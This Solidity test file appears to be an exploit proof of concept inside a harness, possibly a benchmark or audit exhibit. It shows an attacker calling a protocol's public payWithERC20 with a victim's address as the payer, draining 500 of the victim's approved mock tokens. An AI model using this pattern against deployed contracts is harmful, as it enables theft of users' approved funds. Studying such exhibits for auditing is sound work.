// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L09_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Owner enables the token as a payment token and sets a normal agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim has funds and has approved the protocol (normal setup).
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);

        // Register balances before the attack moves funds.
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Attacker calls the public payWithERC20 with victim as fromAddress.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 500e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(VICTIM), 500e18, "victim not drained");
        assertEq(mockToken.balanceOf(ATTACKER), 500e18, "attacker did not gain");
    }
}
